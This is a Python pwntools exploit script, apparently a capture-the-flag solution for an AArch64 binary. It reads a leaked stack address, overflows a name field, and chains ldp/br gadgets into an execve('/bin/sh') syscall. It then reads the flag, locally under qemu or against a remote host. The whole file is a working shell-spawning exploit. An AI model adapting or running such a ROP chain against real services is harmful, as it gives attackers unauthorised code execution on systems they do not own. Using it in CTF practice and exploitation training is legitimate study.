#!/usr/bin/env python3
from pathlib import Path
import re

from pwn import *


ROOT = Path(__file__).resolve().parent
BIN = ROOT / "chall"

context.binary = ELF(str(BIN), checksec=False)
context.arch = "aarch64"
context.log_level = args.LOG or "info"

POP_X0 = 0x400808  # ldp x0, x3, [sp], #0x10; br x3
POP_X1 = 0x400810  # ldp x1, x3, [sp], #0x10; br x3
POP_X2 = 0x400818  # ldp x2, x3, [sp], #0x10; br x3
POP_X8 = 0x400820  # ldp x8, x3, [sp], #0x10; br x3
SVC = 0x400828     # svc #0

OVERFLOW_TO_FP = 12
SP_AFTER_RET_FROM_INPUT = 0x1C


def start():
    if args.REMOTE:
        return remote(args.HOST, int(args.PORT))

    qemu = which("qemu-aarch64") or which("qemu-aarch64-static")
    if not qemu:
        log.error("qemu-aarch64 is required for LOCAL runs; use REMOTE=1 HOST=... PORT=...")

    return process([qemu, str(BIN)], cwd=str(ROOT))


def build_payload(leak):
    input_start = leak - 6
    rop_start = input_start + SP_AFTER_RET_FROM_INPUT
    chain_qwords = 8
    binsh = rop_start + chain_qwords * 8

    payload = flat(
        b"A" * OVERFLOW_TO_FP,
        0,        # restored x29
        POP_X0,   # restored x30; first gadget entered after fill_form returns
        binsh,
        POP_X1,
        0,
        POP_X2,
        0,
        POP_X8,
        221,      # __NR_execve on AArch64
        SVC,
        b"/bin/sh\x00",
    )
    return payload


def main():
    io = start()

    io.sendlineafter(b"Choice: ", b"2")
    leak_line = io.recvline_contains(b"address hint:")
    match = re.search(rb"0x[0-9a-fA-F]+", leak_line)
    if not match:
        log.error("failed to parse stack leak from: %r", leak_line)
    leak = int(match.group(0), 16)
    log.info("stack leak: %#x", leak)

    io.sendlineafter(b"First Name", b"A")
    io.sendlineafter(b"Last Name", build_payload(leak))

    io.sendline(b"cat flag")
    data = io.recvrepeat(1).decode(errors="ignore")
    flag = re.search(r"[A-Za-z0-9_]+\{[^}\n]+\}", data)
    if flag:
        print(f"[+] FLAG: {flag.group(0)}")
    else:
        print(data)
        io.interactive()


if __name__ == "__main__":
    main()
